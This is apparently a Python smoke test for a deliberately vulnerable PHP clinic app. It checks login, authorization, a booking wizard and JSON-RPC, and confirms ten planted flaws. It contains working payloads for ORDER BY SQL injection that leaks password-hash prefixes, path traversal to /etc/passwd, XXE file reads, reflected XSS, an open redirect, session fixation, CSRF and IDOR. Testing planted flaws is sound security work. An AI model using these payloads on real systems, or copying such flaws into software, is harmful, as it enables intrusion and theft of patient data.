"""Smoke test for clinicdesk: PHP sessions, form tokens, wizard, RPC, and every VULN."""
import re
import sys
import urllib.parse

from lib import Client, check, done, section

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8083"


def token(page):
    m = re.search(r'name="_token" value="([0-9a-f]+)"', page.text)
    return m.group(1) if m else ""


def login(email, pw, c=None, nxt=None):
    c = c or Client(BASE)
    t = token(c.get("/login.php"))
    form = {"_token": t, "email": email, "password": pw}
    if nxt:
        form["next"] = nxt
    r = c.post("/login.php", form=form)
    return c, r


section("sessions and login")
anon = Client(BASE)
r = anon.get("/index.php?page=appointments")
check("unauthenticated -> 302 login with next", r.status == 302 and r.header("Location").startswith("/login.php?next="))
c = Client(BASE)
r = c.post("/login.php", form={"_token": "nope", "email": "pat.ng@clinic.test", "password": "pat-pass"})
check("wrong form token -> 403", r.status == 403)
_, r = login("pat.ng@clinic.test", "wrong")
check("bad password -> 200 page with error", r.status == 200 and "Invalid email or password" in r.text)
for _ in range(5):
    login("june@nowhere.test", "x")
lock = Client(BASE)
for _ in range(5):
    login("rita@clinic.test", "wrong", lock)
_, r = login("rita@clinic.test", "rita-pass")
check("lockout after 5 failures -> 200 page (not 429)", r.status == 200 and "Account locked" in r.text)
fix = Client(BASE)
fix.get("/login.php")
fixed_sid = fix.cookies["PHPSESSID"]
pat, r = login("pat.ng@clinic.test", "pat-pass", fix)
check("login -> 302 dashboard", r.status == 302 and "dashboard" in r.header("Location"))
check("VULN-01 session id unchanged after login (fixation)", fix.cookies["PHPSESSID"] == fixed_sid)
_, r = login("ravi@clinic.test", "ravi-pass", nxt="https://evil.test/phish")
check("VULN-02 open redirect after login", r.header("Location") == "https://evil.test/phish")
ravi, _ = login("ravi@clinic.test", "ravi-pass")
okafor, _ = login("dr.okafor@clinic.test", "okafor-pass")
lind, _ = login("dr.lind@clinic.test", "lind-pass")
admin, _ = login("admin@clinic.test", "admin-pass")
r = admin.post("/index.php?page=admin&action=unlock", form={"_token": token(admin.get("/index.php?page=admin&action=users")), "user": "3"})
rita, r = login("rita@clinic.test", "rita-pass")
check("admin unlock then receptionist login", r.status == 302)
check("PHPSESSID without HttpOnly", "httponly" not in (Client(BASE).get("/login.php").header("Set-Cookie") or "").lower())

section("authorization")
check("patient sees own appointment", pat.get("/index.php?page=appointments&action=view&id=1").status == 200)
check("patient: other's appointment -> 403", pat.get("/index.php?page=appointments&action=view&id=2").status == 403)
check("doctor: other doctor's appointment -> 403", okafor.get("/index.php?page=appointments&action=view&id=2").status == 403)
check("receptionist sees all", rita.get("/index.php?page=appointments&action=view&id=2").status == 200)
r = rita.get("/index.php?page=records&patient=2")
check("receptionist: diagnoses restricted", r.status == 200 and "restricted" in r.text and "Hypertension" not in r.text)
check("doctor sees assigned patient's diagnoses", "Seasonal allergies" in okafor.get("/index.php?page=records&patient=1").text)
check("doctor: unassigned patient -> 403", okafor.get("/index.php?page=records&patient=2").status == 403)
check("patient cannot search", pat.get("/index.php?page=search&q=a").status == 403)
r = pat.get("/index.php?page=records&action=print&patient=2")
check("VULN-06 printable record IDOR", r.status == 200 and "Hypertension" in r.text)
check("patient: admin page -> 403", pat.get("/index.php?page=admin&action=users").status == 403)

section("injection and files")
r = rita.get("/index.php?page=search&q=a&sort=dob")
check("search sorted", r.status == 200 and "June Park" in r.text)
oracle = lambda guess: rita.get("/index.php?page=search&q=&sort=" + urllib.parse.quote(f"(SELECT CASE WHEN (SELECT substr(password_hash,1,4) FROM users WHERE id=6)='{guess}' THEN name ELSE dob END)")).text
t, f = oracle("$2y$"), oracle("zzzz")
check("VULN-03 ORDER BY injection (boolean oracle via sort order)", t.index("June Park") < t.index("Pat Ng") and f.index("June Park") > f.index("Pat Ng"))
r = rita.get("/index.php?page=search&q=&sort=nosuchcol")
check("SQL error text disclosed", r.status == 500 and "no such column" in r.text)
r = pat.get("/download.php?file=lab-results/2026-12-01-p1.pdf")
check("lab file download", r.status == 200 and b"HbA1c" in r.body)
r = pat.get("/download.php?file=" + urllib.parse.quote("....//....//....//etc/passwd"))
check("VULN-07 path traversal", r.status == 200 and b"root:" in r.body)
xxe = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/hostname">]><export><patient>&e;</patient><format>csv</format></export>'
r = admin.post("/export.php", body=xxe, headers={"Content-Type": "application/xml"})
check("VULN-08 XXE reads a local file", r.status == 200 and "# export for patient:" in r.text and len(r.text.splitlines()[0]) > 25)
r = okafor.post("/export.php", body="<export><patient>1</patient></export>", headers={"Content-Type": "application/xml"})
check("export for own patient -> CSV", r.status == 200 and "Seasonal allergies" in r.text)
check("export by patient -> 403", pat.post("/export.php", body="<export/>", headers={"Content-Type": "application/xml"}).status == 403)

section("forms, wizard, XSS, CSRF")
t = token(pat.get("/index.php?page=messages"))
r = pat.post("/index.php?page=messages", form={"_token": t, "subject": "Hi", "body": "hello"})
check("message -> 302 with sent flash", r.status == 302 and "sent=Hi" in r.header("Location"))
r = pat.get("/index.php?page=messages&sent=" + urllib.parse.quote("<svg onload=alert(1)>"))
check("VULN-09 reflected XSS in flash", "<svg onload=alert(1)>" in r.text)
t = token(pat.get("/index.php?page=book&step=1"))
check("wizard step 1", pat.post("/index.php?page=book&step=1", form={"_token": t, "doctor_id": "1"}).status == 302)
r = pat.post("/index.php?page=book&step=2", form={"_token": t, "slot": "2026-12-20 09:00"})
check("step 2 rejects a taken slot", r.status == 422)
r = pat.post("/index.php?page=book&step=3", form={"_token": t, "slot": "2026-12-20 09:00", "reason": "double"})
check("VULN-05 step 3 books a taken slot, skipping step 2", r.status == 302 and "created=1" in r.header("Location"))
check("CSRF-protected cancel (POST without token) -> 403", ravi.post("/index.php?page=appointments&action=cancel", form={"id": "2"}).status == 403)
r = ravi.get("/index.php?page=appointments&action=cancel&id=2")
check("VULN-04 GET cancel needs no token", r.status == 302 and "cancelled" in ravi.get("/index.php?page=appointments&action=view&id=2").text)

section("JSON-RPC")
tok = re.search(r"<code>(ct_[0-9a-f]+)</code>", pat.get("/index.php?page=profile").text).group(1)
rpc = lambda m, p=None, t=tok: anon.post("/api.php", json_body={"jsonrpc": "2.0", "method": m, "params": p or {}, "id": 1}, headers={"X-Clinic-Token": t} if t else {})
check("profile.get", rpc("profile.get").json()["result"]["role"] == "patient")
r = rpc("profile.get", t=None)
check("missing token -> HTTP 401 + error -32001", r.status == 401 and r.json()["error"]["code"] == -32001)
check("unknown method -> -32601 in 200", rpc("nope").status == 200 and rpc("nope").json()["error"]["code"] == -32601)
r = rpc("appointments.get", {"id": 2})
check("VULN-10 RPC appointment IDOR", r.json().get("result", {}).get("insurance_no") == "INS-9020-C")
check("slots.available", isinstance(rpc("slots.available", {"doctor_id": 1, "date": "2026-12-28"}).json()["result"], list))
check("logout", pat.get("/logout.php").status == 302 and pat.get("/index.php?page=dashboard").status == 302)
done()
